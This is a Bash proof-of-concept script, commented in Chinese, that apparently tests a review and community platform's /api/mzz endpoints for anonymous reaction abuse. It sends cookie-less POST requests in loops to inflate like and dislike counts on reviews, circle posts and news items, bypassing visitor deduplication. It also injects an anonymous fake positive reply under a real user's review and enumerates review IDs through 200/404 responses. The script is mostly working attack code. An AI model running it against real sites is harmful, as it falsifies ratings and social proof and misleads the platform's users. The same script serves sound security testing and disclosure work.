#!/usr/bin/env bash
# 自研评测/社区平台 reactions 互动写接口匿名完整性操纵验证
# 同一后端 /api/mzz/* 三个面：reviews 评论 / circle 圈子帖子 / news 资讯
# 用法:
#   bash mzz_reactions_anon_inflate.sh review https://<TARGET> <target_type> <target_id> <review_id>
#   bash mzz_reactions_anon_inflate.sh post   https://<TARGET> <post_id>
#   bash mzz_reactions_anon_inflate.sh news   https://<TARGET> <news_slug>
# 前置: 无需账号/Cookie/X-MZZ-Session/验证码；执行机有系统代理必须 --noproxy '*' 或 --resolve 直连源站
set -u
MODE="${1:?MODE=review|post|news}"
BASE="${2:?BASE}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"

# 关键：不加 -c/-b，不复用 cookie jar；-H 'Cookie:' 确保空 Cookie（服务端去重靠 mzz_anonymous_interaction）
CURL=(curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -H 'Cookie:')
STAMP=$(date +%s)

jget() { python3 -c 'import json,sys;d=json.load(sys.stdin);print(" ".join(f"{k}={d.get(k)}" for k in ("reaction","like_count","dislike_count") if k in d))' 2>/dev/null || cat; }

case "$MODE" in
# ---------------------------------------------------------------- 评论面
review)
  TTYPE="${3:-account_provider}"; TID="${4:-1}"; RID="${5:-1}"
  echo "== [0] 基线：匿名读目标评论当前计数 =="
  "${CURL[@]}" "$BASE/api/mzz/reviews?target_type=$TTYPE&target_id=$TID&limit=50" \
    | tr ',' '\n' | grep -Ei '"id"|like_count|dislike_count|reply_count' | head -40
  # 判据: 记下 review_id=$RID 的 like_count 基线值

  echo; echo "== [1] 匿名点赞（零 Cookie） =="
  "${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/reviews/$RID/reactions" \
    --data '{"reaction":"like"}'
  # 判据: 200 {"reaction":"like","like_count":<基线+1>,"dislike_count":N,"reply_count":N}

  echo; echo "== [2] 无身份去重 / 无频率限制：0.3s 间隔连发 6 次 =="
  for i in $(seq 1 6); do
    printf 'react #%s -> ' "$i"
    "${CURL[@]}" -o r.json -w '%{http_code} ' -X POST "$BASE/api/mzz/reviews/$RID/reactions" \
      --data '{"reaction":"like"}'
    tr ',' '\n' < r.json | grep -E 'like_count|user_reaction' | tr '\n' ' '
    echo
    sleep 0.3
  done
  # 判据: 6 发全 200，like_count 逐次 +1，无 429，user_reaction 恒为 null（不绑定身份、不可撤销）

  echo; echo "== [3] 反向计数：点踩同样可写 =="
  "${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/reviews/$RID/reactions" \
    --data '{"reaction":"dislike"}'
  # 判据: 200 dislike_count 递增

  echo; echo "== [4] 匿名回复注入：向真实用户评论挂公开回复 =="
  BODY=$(printf '{"target_type":"%s","target_id":%s,"rating":5,"content":"同感，我也在这家店咨询过，客服回复很及时，价格说明也很清楚，整体体验不错。canary-%s","parent_review_id":%s}' \
    "$TTYPE" "$TID" "$STAMP" "$RID")
  "${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/reviews" --data "$BODY"
  # 判据: 200 + item.id 自增 + item.parent_review_id=$RID + item.root_review_id=$RID
  #       + item.reply_depth=1 + item.is_public=true + item.author_label="匿名用户"
  #       + message="回复已发布。"

  echo; echo "== [5] 匿名回读：确认注入回复对任意访客可见 =="
  "${CURL[@]}" "$BASE/api/mzz/reviews?target_type=$TTYPE&target_id=$TID&limit=50" \
    | tr ',' '\n' | grep -Ei 'parent_review_id|root_review_id|is_public|author_label|canary-' | head -40

  echo; echo "== [6] 评论 id 存在性 oracle（按 id 直接寻址，200 vs 404） =="
  printf 'valid   -> '; "${CURL[@]}" -o /dev/null -w '%{http_code}\n' -X POST "$BASE/api/mzz/reviews/$RID/reactions" --data '{"reaction":"like"}'
  printf 'invalid -> '; "${CURL[@]}" -o /dev/null -w '%{http_code}\n' -X POST "$BASE/api/mzz/reviews/9999999/reactions" --data '{"reaction":"like"}'
  # 判据: 有效 id=200，不存在 id=404 {"detail":"评论不存在或暂不可互动"} → 可枚举全站评论 id
  # 注意: /api/mzz/reviews 创建面有「出口IP+target_id ~3 条/分钟」限速，被 429 换 target_id 或等 1 分钟；
  #       reactions 端点实测无任何限速。
  ;;

# ---------------------------------------------------------------- 圈子帖子面
post)
  PID="${3:?post_id}"
  echo "== [0] 基线：匿名读帖子计数 =="
  "${CURL[@]}" "$BASE/api/mzz/circle/posts/$PID" | tee base.json | grep -Eo '"(like_count|dislike_count)":[0-9]+'
  # 判据: 200 且 like_count / dislike_count 存在（原值记为基线，例: like_count:0）

  echo; echo "== [1] 无任何会话头匿名点赞 =="
  "${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/circle/posts/$PID/reactions" \
    --data '{"reaction":"like"}'
  # 判据: 200 {"reaction":"like","like_count":1,"dislike_count":0}  ← 无 Cookie / 无 token
  # 若回 401 {"detail":"请先登录…"} → 该面鉴权正常，不成立

  echo; echo "== [2] 丢 Cookie 连发 3 次：验证无身份去重、可无限刷 =="
  for i in 1 2 3; do
    printf 'anon like #%s -> ' "$i"
    "${CURL[@]}" -o r.json -w '%{http_code} ' -X POST "$BASE/api/mzz/circle/posts/$PID/reactions" \
      --data '{"reaction":"like"}'
    jget < r.json; echo
    sleep 0.3
  done
  # 判据: 三次均 200，like_count 依次 2/3/4，无 429
  # ⚠ 必须每发都空 Cookie。若沿用首次响应下发的 mzz_anonymous_interaction，
  #    再次点同一 reaction 会变成切换: {"reaction":null,"like_count":N-1}

  echo; echo "== [3] 回读确认持久化 =="
  "${CURL[@]}" "$BASE/api/mzz/circle/posts/$PID" | grep -Eo '"(like_count|dislike_count)":[0-9]+'
  # 判据: like_count 与上一步末值一致

  echo; echo "== [4] 阴性对照：同站写操作确实要求登录 =="
  printf 'create post -> '; "${CURL[@]}" -o /dev/null -w '%{http_code} ' -X POST "$BASE/api/mzz/circle/posts" --data '{"title":"x","content":"x"}'; echo '(期望 401 请先登录)'
  printf 'withdraw    -> '; "${CURL[@]}" -o /dev/null -w '%{http_code} ' -X POST "$BASE/api/mzz/circle/posts/$PID/withdraw"; echo '(期望 401)'
  # 判据: 创建/撤回都 401，只有 reactions 200 → 鉴权缺口仅限 reactions 面

  echo; echo "== [5] 点踩同样可写 =="
  "${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/circle/posts/$PID/reactions" --data '{"reaction":"dislike"}'
  ;;

# ---------------------------------------------------------------- 资讯面
news)
  SLUG="${3:?news_slug}"
  echo "== [0] 基线 =="
  "${CURL[@]}" "$BASE/api/mzz/news/$SLUG" | grep -Eo '"(like_count|dislike_count)":[0-9]+'

  echo; echo "== [1] 匿名点赞（空 Cookie） =="
  "${CURL[@]}" -w '\nHTTP=%{http_code}\n' -X POST "$BASE/api/mzz/news/$SLUG/reactions" --data '{"reaction":"like"}'

  echo; echo "== [2] 连发两次，确认逐次 +1 =="
  for i in 1 2; do
    printf 'anon like #%s -> ' "$i"
    "${CURL[@]}" -o r.json -w '%{http_code} ' -X POST "$BASE/api/mzz/news/$SLUG/reactions" --data '{"reaction":"like"}'
    jget < r.json; echo
  done
  # 判据: 连续两次 200，like_count 逐次 +1（缺陷面不止圈子帖子）
  ;;
esac

# ------------------------------------------------------------------ 通用注意
# - 三个 reactions 端点均无服务端会话校验；前端只在 chunk 里做 `if(!(0,f.V)()) return "登录后表态"`，
#   属客户端 gating，可被直接绕开。
# - 服务端会用 mzz_anonymous_interaction cookie 做「同一访客」去重（toggle 语义），
#   因此判定「无限刷」时每个请求都必须丢弃该 cookie；否则看到的是切换而非累加。
# - 无撤销接口，测试只写最小量（历史测试残留：post 192 +4 赞、某资讯 slug +2 赞）。
# - 影响面：展示计数 / 排序 / 社会证明，属业务逻辑完整性（medium），
#   不要升级表述为数据篡改、越权读写业务数据或 RCE。